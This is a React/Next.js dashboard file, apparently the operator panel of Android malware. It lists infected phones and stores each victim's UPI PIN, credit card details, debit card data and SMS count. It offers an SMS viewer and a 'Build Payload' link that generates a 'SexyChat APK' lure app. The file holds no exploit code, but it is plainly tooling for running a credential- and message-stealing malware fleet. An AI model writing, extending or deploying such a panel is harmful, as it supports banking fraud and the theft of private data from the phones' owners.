import { useState, useEffect } from 'react';
import { useRouter } from 'next/router';
import toast from 'react-hot-toast';

interface Device {
  id: string;
  phone: string;
  battery: string;
  is_online: boolean;
  model: string;
  network: string;
  last_seen: string;
  notes: string;
  folder: string;
  locked: boolean;
  upi_pin: string;
  cc_details: string;
  debit_card: string;
  sms_count: number;
}

export default function Dashboard() {
  const router = useRouter();
  const [devices, setDevices] = useState<Device[]>([]);
  const [loading, setLoading] = useState(true);
  const [activeTab, setActiveTab] = useState('dashboard');
  const [pulseMessages, setPulseMessages] = useState<string[]>([]);

  useEffect(() => {
    const token = localStorage.getItem('papi_token');
    if (!token) {
      setTimeout(() => {
        const retryToken = localStorage.getItem('papi_token');
        if (!retryToken) {
          router.replace('/login');
          return;
        }
        loadDevices();
      }, 200);
      return;
    }
    loadDevices();
    addPulseMessage('Fleet Synced — Fetched /clients telemetry');
  }, [router]);

  const addPulseMessage = (msg: string) => {
    setPulseMessages(prev => [`${new Date().toLocaleTimeString()} • ${msg}`, ...prev].slice(0, 5));
  };

  const loadDevices = async () => {
    setLoading(true);
    try {
      const res = await fetch('/api/devices', {
        headers: { Authorization: 'Bearer ' + localStorage.getItem('papi_token') },
      });
      const data = await res.json();
      setDevices(data.devices || []);
      addPulseMessage(`Loaded ${data.devices?.length || 0} devices`);
    } catch (error) {
      toast.error('Failed to load devices');
    } finally {
      setLoading(false);
    }
  };

  const onlineCount = devices.filter(d => d.is_online).length;
  const offlineCount = devices.length - onlineCount;

  return (
    <div style={{ minHeight: '100vh', background: '#0A0F0D', color: '#fff', fontFamily: 'system-ui, sans-serif', paddingBottom: '60px' }}>
      {/* Top Navigation */}
      <div style={{ background: '#0F1410', padding: '10px 15px', display: 'flex', alignItems: 'center', gap: '10px', borderBottom: '1px solid #1a2f1a' }}>
        <button onClick={() => setActiveTab('dashboard')} style={{ padding: '6px 16px', background: activeTab === 'dashboard' ? '#00FF41' : 'transparent', color: activeTab === 'dashboard' ? '#000' : '#fff', border: 'none', borderRadius: '20px', fontWeight: 'bold', fontSize: '14px', cursor: 'pointer' }}>
          Dashboard
        </button>
        <button onClick={() => setActiveTab('devices')} style={{ padding: '6px 16px', background: activeTab === 'devices' ? '#00FF41' : 'transparent', color: activeTab === 'devices' ? '#000' : '#fff', border: 'none', borderRadius: '20px', fontWeight: 'bold', fontSize: '14px', cursor: 'pointer' }}>
          Devices
        </button>
        <div style={{ marginLeft: 'auto', padding: '6px 12px', background: '#1a2f1a', borderRadius: '20px', fontSize: '12px', color: '#00FF41' }}>
          ● {Math.floor(Math.random() * 2000 + 500)}ms • 10s
        </div>
      </div>

      {/* Main Content */}
      <div style={{ padding: '20px 15px' }}>
        {/* Stats Cards */}
        <div style={{ background: '#0F1410', border: '1px solid #1a2f1a', borderRadius: '20px', padding: '20px', marginBottom: '15px' }}>
          <div style={{ display: 'flex', alignItems: 'center', gap: '15px' }}>
            <div style={{ width: '50px', height: '50px', background: '#1a2f1a', borderRadius: '12px', display: 'flex', alignItems: 'center', justifyContent: 'center', fontSize: '24px' }}>📱</div>
            <div>
              <p style={{ margin: 0, color: '#888', fontSize: '14px' }}>Total Devices</p>
              <h2 style={{ margin: 0, color: '#00FF41', fontSize: '32px', fontWeight: 'bold' }}>{devices.length}</h2>
            </div>
          </div>
        </div>

        <div style={{ display: 'grid', gridTemplateColumns: '1fr 1fr', gap: '15px', marginBottom: '15px' }}>
          <div style={{ background: '#0F1410', border: '1px solid #1a2f1a', borderRadius: '20px', padding: '20px' }}>
            <div style={{ width: '40px', height: '40px', background: '#1a2f1a', borderRadius: '10px', display: 'flex', alignItems: 'center', justifyContent: 'center', fontSize: '20px', marginBottom: '10px' }}>📶</div>
            <p style={{ margin: 0, color: '#888', fontSize: '12px' }}>Online</p>
            <h3 style={{ margin: 0, color: '#00FF41', fontSize: '24px', fontWeight: 'bold' }}>{onlineCount}</h3>
          </div>
          <div style={{ background: '#0F1410', border: '1px solid #1a2f1a', borderRadius: '20px', padding: '20px' }}>
            <div style={{ width: '40px', height: '40px', background: '#1a2f1a', borderRadius: '10px', display: 'flex', alignItems: 'center', justifyContent: 'center', fontSize: '20px', marginBottom: '10px' }}>📴</div>
            <p style={{ margin: 0, color: '#888', fontSize: '12px' }}>Offline</p>
            <h3 style={{ margin: 0, color: '#FF4081', fontSize: '24px', fontWeight: 'bold' }}>{offlineCount}</h3>
          </div>
        </div>

        {/* Quick Actions */}
        <div style={{ display: 'grid', gridTemplateColumns: '1fr 1fr', gap: '15px', marginBottom: '15px' }}>
          <div onClick={() => setActiveTab('devices')} style={{ background: '#0F1410', border: '1px solid #1a2f1a', borderRadius: '20px', padding: '20px', cursor: 'pointer' }}>
            <div style={{ width: '40px', height: '40px', background: '#1a2f1a', borderRadius: '10px', display: 'flex', alignItems: 'center', justifyContent: 'center', fontSize: '20px', marginBottom: '10px' }}>📱</div>
            <p style={{ margin: 0, fontWeight: 'bold' }}>Devices</p>
            <p style={{ margin: 0, color: '#888', fontSize: '12px' }}>{devices.length} connected</p>
          </div>
          <div onClick={() => setActiveTab('sms')} style={{ background: '#0F1410', border: '1px solid #1a2f1a', borderRadius: '20px', padding: '20px', cursor: 'pointer' }}>
            <div style={{ width: '40px', height: '40px', background: '#1a2f1a', borderRadius: '10px', display: 'flex', alignItems: 'center', justifyContent: 'center', fontSize: '20px', marginBottom: '10px' }}>💬</div>
            <p style={{ margin: 0, fontWeight: 'bold' }}>Messages</p>
            <p style={{ margin: 0, color: '#888', fontSize: '12px' }}>View all SMS</p>
          </div>
        </div>

        {/* Action List */}
        <div style={{ background: '#0F1410', border: '1px solid #1a2f1a', borderRadius: '20px', padding: '20px', marginBottom: '15px' }}>
          <div onClick={() => setActiveTab('settings')} style={{ display: 'flex', alignItems: 'center', gap: '15px', padding: '15px 0', borderBottom: '1px solid #1a2f1a', cursor: 'pointer' }}>
            <div style={{ width: '40px', height: '40px', background: '#1a2f1a', borderRadius: '10px', display: 'flex', alignItems: 'center', justifyContent: 'center', fontSize: '20px' }}>⚙️</div>
            <div style={{ flex: 1 }}>
              <p style={{ margin: 0, fontWeight: 'bold' }}>Settings</p>
              <p style={{ margin: 0, color: '#888', fontSize: '12px' }}>Configure</p>
            </div>
            <span style={{ color: '#888' }}>→</span>
          </div>
          <div onClick={() => setActiveTab('devices')} style={{ display: 'flex', alignItems: 'center', gap: '15px', padding: '15px 0', borderBottom: '1px solid #1a2f1a', cursor: 'pointer' }}>
            <div style={{ width: '40px', height: '40px', background: '#1a2f1a', borderRadius: '10px', display: 'flex', alignItems: 'center', justifyContent: 'center', fontSize: '20px' }}>📋</div>
            <div style={{ flex: 1 }}>
              <p style={{ margin: 0, fontWeight: 'bold' }}>View All Devices</p>
              <p style={{ margin: 0, color: '#888', fontSize: '12px' }}>{onlineCount} active, {offlineCount} idle • Tap to manage</p>
            </div>
            <span style={{ color: '#888' }}>→</span>
          </div>
          <div onClick={() => router.push('/payload-builder')} style={{ display: 'flex', alignItems: 'center', gap: '15px', padding: '15px 0', cursor: 'pointer' }}>
            <div style={{ width: '40px', height: '40px', background: '#1a2f1a', borderRadius: '10px', display: 'flex', alignItems: 'center', justifyContent: 'center', fontSize: '20px' }}>🔥</div>
            <div style={{ flex: 1 }}>
              <p style={{ margin: 0, fontWeight: 'bold' }}>Build Payload</p>
              <p style={{ margin: 0, color: '#888', fontSize: '12px' }}>Create SexyChat APK</p>
            </div>
            <span style={{ color: '#888' }}>→</span>
          </div>
        </div>
      </div>

      {/* Live Pulse */}
      <div style={{ position: 'fixed', bottom: '60px', left: 0, right: 0, background: '#0F1410', borderTop: '1px solid #1a2f1a', padding: '10px 15px' }}>
        <div style={{ display: 'flex', alignItems: 'center', gap: '10px' }}>
          <span style={{ background: '#00FF41', color: '#000', padding: '2px 8px', borderRadius: '10px', fontSize: '10px', fontWeight: 'bold' }}>LIVE PULSE</span>
          <span style={{ background: '#1a2f1a', color: '#00FF41', padding: '2px 8px', borderRadius: '10px', fontSize: '10px' }}>{pulseMessages.length}</span>
          <span style={{ color: '#888', fontSize: '11px', flex: 1, overflow: 'hidden', textOverflow: 'ellipsis', whiteSpace: 'nowrap' }}>
            {pulseMessages[0] || 'Waiting for updates...'}
          </span>
        </div>
      </div>

      {/* Bottom Navigation */}
      <div style={{ position: 'fixed', bottom: 0, left: 0, right: 0, background: '#0F1410', borderTop: '1px solid #1a2f1a', display: 'flex', justifyContent: 'space-around', padding: '10px 0' }}>
        {[
          { id: 'home', icon: '🏠', label: 'Home' },
          { id: 'devices', icon: '📱', label: 'Devices' },
          { id: 'quick', icon: '⚡', label: 'Quick' },
          { id: 'sms', icon: '💬', label: 'SMS' },
          { id: 'pulse', icon: '📊', label: 'Pulse' },
        ].map(tab => (
          <button
            key={tab.id}
            onClick={() => {
              setActiveTab(tab.id);
              if (tab.id === 'home') router.push('/dashboard');
              if (tab.id === 'devices') setActiveTab('devices');
              if (tab.id === 'sms') setActiveTab('sms');
              if (tab.id === 'pulse') setActiveTab('pulse');
            }}
            style={{ background: 'none', border: 'none', color: activeTab === tab.id ? '#00FF41' : '#888', fontSize: '10px', cursor: 'pointer', display: 'flex', flexDirection: 'column', alignItems: 'center', gap: '2px' }}
          >
            <span style={{ fontSize: '18px' }}>{tab.icon}</span>
            {tab.label}
          </button>
        ))}
      </div>
    </div>
  );
}
